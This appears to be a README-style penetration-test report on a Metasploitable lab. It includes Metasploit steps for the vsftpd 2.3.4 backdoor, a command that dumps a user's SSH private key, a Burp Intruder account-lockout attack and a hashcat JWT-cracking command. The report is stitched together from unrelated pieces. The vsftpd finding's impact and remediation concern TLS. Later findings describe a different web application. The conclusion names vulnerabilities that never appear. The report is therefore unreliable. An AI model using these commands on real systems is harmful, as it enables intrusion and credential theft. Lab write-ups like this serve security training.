<!-- ============ BANNER ============ -->
<div align="center">

<a href="https://git.io/typing-svg">
  <img src="https://readme-typing-svg.demolab.com?font=Fira+Code&weight=200&size=55&pause=2000&color=007BFF&center=true&vCenter=true&&height=300&width=1500&lines=%24+Vulnerability+Assessment+Report;" 
    alt="Typing SVG" />
</a>

</div>

**Disclaimer:** 

This assessment was performed against an intentionally vulnerable virtual machine (Metasploitable) in an isolated, self-owned lab network. No production systems or third-party assets were tested. Nothing in this repository should be used against systems you do not own or have explicit written permission to test. 

---

## `> Executive Summary`

```bash
Assesor:         Madimetja Komape 
Engagement:      Internal Penetration Test, Metasploitable Homelab 
Scope:           Network and service assessment of a single intentionally vulnerable machine on an isolated lab environment 
Methadology:     PTES (Penetration Testing Execution Standard) 
```

For this project, I assessed the security of a Metasploitable virtual machine using a hybrid approach of **manual testing** (enumeration, exploitation, and validation) and **automated scanning with Tenable Nessus**. All testing was done in an isolated network with no connection to production systems.

I chose four vulnerabilities to report in detail: two I discovered through manual testing and two that Nessus identified. I then **manually exploited all four** to confirm they were real and to understand their impact.

---

## `> Risk Rating Definitions`

| Rating | Definition |
|--------|------------|
| **Critical** | These are trivially exploitable flaws that can give an unauthenticated attacker full control of the host. They typically require little skill, use publicly available exploits, and demands immediate remediation. |
| **High** | These have potential for an attacker to gain unauthorized access, control, alter, or delete data and system resources. They may require some conditions or additional steps to reach full compromise. |
| **Medium** | These are weaknesses that are not directly exploitable for full compromise but, combined with other factors, could lead to compromise of the host or its data. |
| **Low** | These have very low likelihood or very low impact of exploitation.  |
| **Informational** | These are not directly exploitable but deviates from security best practice or aids reconnaissance. |

---

## `> Findings`

### Finding 1: `vsftpd 2.3.4 Backdoor`

**Risk Rating:** ` Critical `

**Description:** 

The machine uses an outdated version of the vsftpd (Very Secure FTP Daemon) service that has an intentionally injected a backdoor vulnerability in the source code packages. 


### `$ Reproduction Steps:`

1. **Reconnaissance:** Perform a **Service & Version** scan using Nmap to identify open ports and services on the target machine.
   ```bash
   Terminal Commands:
   
   i. nmap -sV <Target Machine IP> -T4

   Notes:
   
   - Observe that the Nmap scan provides an array of open ports and running services, along with the service versions.
   - Note that FTP (File Transfer Protocol) port 21 is open and running the outdated vsftpd-version 2.3.4
   ```
  <p align="center">
  <img src="./vsftpd_Screenshots/Nmap_Port_Service_&_Version_Scan.png" alt="Nmap Scan Results" width="900" />
</p>
   
2. **Weaponisation:** Launch Metasploit Framework and find the `vsftpd_234_backdoor` exploit.
   ```bash
   Terminal Commands:
   
   i.   msfconsole
   ii.  search vsftpd

   Notes:
   
   - Note the publicly available Backdoor Command Execution Exploit for vsftpd 2.3.4
   ```
   <p align="center">
    <img src="./vsftpd_Screenshots/Finding_vsftpd_exploit_on_Metasploit_Framework.png" alt="Metasploit Framework" width="900" />
</p>

3. **Exploitation:** Use the available `vsftpd_234_backdoor` module, and set the necessary parameters for execution, execute the exploit.
    ```bash
   Terminal Commands:
   
   i.    use 1
   ii.   set RHOSTS <Target Machine IP>
   iii.  set LHOST <Attacker Machine IP>
   iv.   run

   Notes:
   
   - Observe that the backdoor exploit triggers the vulnerability in vsftpd that creates a session for the attacker and grants shell access, allowing for command execution on the target machine.
   ```
   <p align="center">
    <img src="./vsftpd_Screenshots/Use_of_vsftpd_234_backdoor_exploit.png" alt="Nmap Scan Results" width="900" />
</p>
    
4. **Post Exploitation:** Use the available reverse shell to navigate the machine file system, find and enumerate sensitive user or system data.
    ```bash
   Terminal Commands:
   
   i.    ls
   ii.   pwd
   iii.  cd /home/msfadmin 
   iv.   ls .ssh
   v.    cat .ssh/id_rsa         (Dump ssh private key)
   ```
   <p align="center">
    <img src="./vsftpd_Screenshots/File_system_enumeration.png" alt="File System Enumeration" width="900" />
     
    <img src="./vsftpd_Screenshots/Sensitive_ssh_file_enumeration.png" alt="File Enumeration" width="900" />

    <img src="./vsftpd_Screenshots/Dumping_ssh_private_key.png" alt="Credential Dump" width="900" />
</p>
    
### `$ Business Impact:`

An attacker could passively intercept and capture any sensitive data, including user credentials, payment card data (PAN, CVV), session tokens, and personal information transmitted between users and the application. In a real-world scenario, this exposes the organization to account takeover, data breaches, and regulatory non-compliance.

**Screenshot References:**
- Screenshot_01_Insecure URL scheme.png
- Screenshot_02_Plaintext credentials.png

**Remediation:**
- Configure servers to negotiate TLS 1.2 and TLS 1.3 across the entire application. Use TLS 1.1 & 1.0 only where necessary.
- Obtain a valid X.509v3 TLS certificate from a trusted certificate authority and configure the web server to serve all content exclusively over HTTPS on port 443. Configure the server to redirect all HTTP requests (port 80) to their HTTPS equivalent. 
- Enable the Strict-Transport-Security (HSTS) header to prevent protocol downgrade and force browsers to only connect via HTTPS on future visits. 
- Ensure all cookies, particularly session cookies, are set with the Secure and HttpOnly flags so they cannot be transmitted over an unencrypted connection or accessed via client-side scripts.

**Recommended Frameworks**
1. NIST SP 800-52 Rev. 2 - Guidelines for the Selection, Configuration, and Use of Transport Layer Security (TLS) Implementations: [https://nvlpubs.nist.gov/nistpubs/SpecialPublications/NIST.SP.800-52r2.pdf] 
2. OWASP Transport Layer Protection Cheat Sheet: [https://cheatsheetseries.owasp.org/cheatsheets/Transport_Layer_Security_Cheat_Sheet.html]

---

### Finding 2: Weak Password Policy

**Risk Rating:** Medium

**Description:**
The application enforces only a minimum length password policy during account registration, with no additional requirements. The application imposes no restructions on password reuse, or checks against commonly used or previously breached passwords. This increases the likelihood of user accounts being compromised via guessing or automated attacks.

**Reproduction Steps:**
1. Navigate to the registration page at the endpoint http://<target-host>/register.
2. Enter a valid email address and set the password field to a short value: "pass".
3. Submit the registration form, and observe the enforced minimum password length requirement.
4. Erase the previous password and set the password field to a weak, common value: "password".
5. Observe that the account is created successfully with only a minimum length check, but no requirement for uppercase/numbers/special characters, and no check against common password lists. 
6. Navigate to your user profile page at the endpoint http://<target-host>/profile.
7. Change the account password by setting the value of the new password as the value of the old password ("password")
8. Observe that the password is successfully changed, with no restrictions on password reuse.

**Business Impact:**
An attacker could exploit the weak password policies successfully guessing credentials via techniques such as brute-force attacks. This raises the risk of account takeover and data breach across the user base.

**Screenshot References:**
- Screenshot_03_Minimum_length_password_enforcement
- Screenshot_04_Weak_password_registration
- Screenshot_05_Successfully_registered_account
- Screenshot_06_Password_changed

**Remediation:**
- Supplement the existing minimum length requirement with a check against known breached and commonly used passwords.
- Restrictions the use of contextual strings in the password such as those that match or closely resemble the username, email address, or application name.
- Restrict password reuse. 
- Apply password policy validation consistently across all relevant endpoints such as registration, and password change

**Recommended Frameworks**
1. NIST SP 800-63B-4 - Digital Identity Guidelines - Section 3.1.1 (Passwords): [https://nvlpubs.nist.gov/nistpubs/SpecialPublications/NIST.SP.800-63B-4.pdf]
2. OWASP Authentication Cheat Sheet: [https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html]

---

### Finding 3: Denial of Service 

**Risk Rating:** Medium

**Description:**
The application implements an account lockout control that permanently locks a user account after 15 consecutive failed login attempts, requiring administrator to unlock the account. This mechanism can be abused by attackers to prevent legitimate users from accessing their accounts. 

**Reproduction Steps:**
1. Navigate to the registration page at the endpoint http://<target-host>/register, and register a valid account. 
2. Configure Burp Suite as an intercepting proxy and set the browser to route traffic through it (127.0.0.1:8080, or your configured listener port).
3. Navigate to the applications login page and submit one failed login attempt using the valid account email with an incorrect password.
4. Capture this POST request in Burp Suite via the Http History and send the request to Intruder
5. In Burp Intruder, navigate to the Positions tab clear any auto-detected payload markers and manually highlight the password field value, then click Add to mark it as the point of injection
6. Navigate to the Payloads tab, and set Payload Type to Simple List and add a list of at most 20 incorrect passwords (e.g., wrongpass1, wrongpass2, wrongpass3) ensuring none match the real password of the valid account.
7. Start Attack and observe Burp Intruder conscutively fail login attempts, and stop when the attack has completed 20 attempts.
8. Navigate to the user login page at the endpoint http://<target-host>/login, and attempt to log in to the user account with the correct credentials.
9. Observe that the application returns an account locked error message requiring administrator intervention to unlock.

**Business Impact:**
An attacker could enumerate valid user email addresses and permanently lock those users out of their account without knowing their password. This could weaponised to target specific users maliciously, or deployed at scale to lock out large portions of the user base simultaneously, causing significant service disruption, and the requirement for manual admin intervention could create prolongued downtime.

**Screenshot References:**
- Screenshot_07_Payload_injection_Point
- Screenshot_08_Intruder_attack
- Screenshot_09_Account Lockout

**Remediation:**
-  Impement a bot detection and mitigation challenge after an approximate number of 5 failed attempts as a first line of defence before account lockout is triggered.
- Replace permanent account lockout with a temporary, time-based lockout that automatically resolves without administrator intervention, to reduce the denial of service impact.
- Implement IP-based rate limiting in addition to account-based lockout to ensure that attackers cycling through accounts from a single IP can be throttled.
- Provide a self-service account recovery mechanism such as an email-based unlock link so users can restore access without administrator involvement.
- Alert account owners via email when multiple failed login attempts are detected against their account.

**Recommended Guidelines**
1. NIST SP 800-63B-4 - Digital Identity Guidelines - Section 3.2.2 (Rate Limiting): [https://nvlpubs.nist.gov/nistpubs/SpecialPublications/NIST.SP.800-63B-4.pdf]
2. OWASP Authentication Cheat Sheet: [https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html]

---

### Finding 4: Weak JWT Secret

**Risk Rating:** High

**Description:**
The application uses a weak, hardcoded string ("password") as the HS256 signing secret for all JSON Web Tokens across the entire application.

**Reproduction Steps:**
1. Authenticate as User A and navigate to the browse/landing page of the site at the endpoint http://<target-host>.
2. Configure Burp Suite as an intercepting proxy and set the browser to route traffic through it (127.0.0.1:8080, or your configured listener port).
4. In the Burp suite Http History navigate to the endpoint /api/auth/me and copy the JWT in the request header.
4. Run the captured JWT against a common password wordlist using hashcat with the following command: hashcat -a 0 -m 16500 <captured_jwt> /usr/share/wordlists/rockyou.txt
5. Observe that hashact recovers the JWT signing secret: "password"

**Business Impact:**
Any attacker who captures a single JWT from any user can crack the application-wide signing secret in seconds and subsequently forge valid authentication tokens for any user on the platform including buyers, sellers and administrators. This enables complete, silent account takeover of any account without requiring a password.

**Screenshot References:**


**Remediation:**
- Replace the hardcoded secret immediately with a cryptographically random, high-entropy secret key of at least 256 bits (32 bytes), generated using a secure random number generator.
- Store the secret exclusively as an environment variable.
- Invalidate all existing JWTs immediately upon rotating the secret 
- Implement JWT expiry times that are as short as practical for the use case with a refresh token mechanism, minimising the window of exposure if a token is compromised.
- Switch to RS256 (asymmetric signing) to ensure that even if the public key is exposed, tokens cannot be forged without the private key.

**Recommended Guidelines**
1. OWASP JWT Security Cheat Sheet: [https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html]

---

## Conclusion

In this project I identified countless vulnerabilities across the application, spanning the entire risk rating scheme: High, Medium, and Low severities, however the report intentionally details only high, and critical severity vulnerabilites. Metasploitable is intentionally vulnerable, so these results are expected. They still reflect common real-world failures such as unpatched software, weak credentials, and unnecessary exposed services. Addressing the recommendations above would remove most of the identified risk, and combining automated scanning with manual validation provides the most complete picture of exposure.


Top priorities for the development team, in order:

1. Command Injection and Unrestricted File Upload:
2. Authentication hardening
3. Authorization checks 
4. Output encoding and input validation 
5. Operational controls 
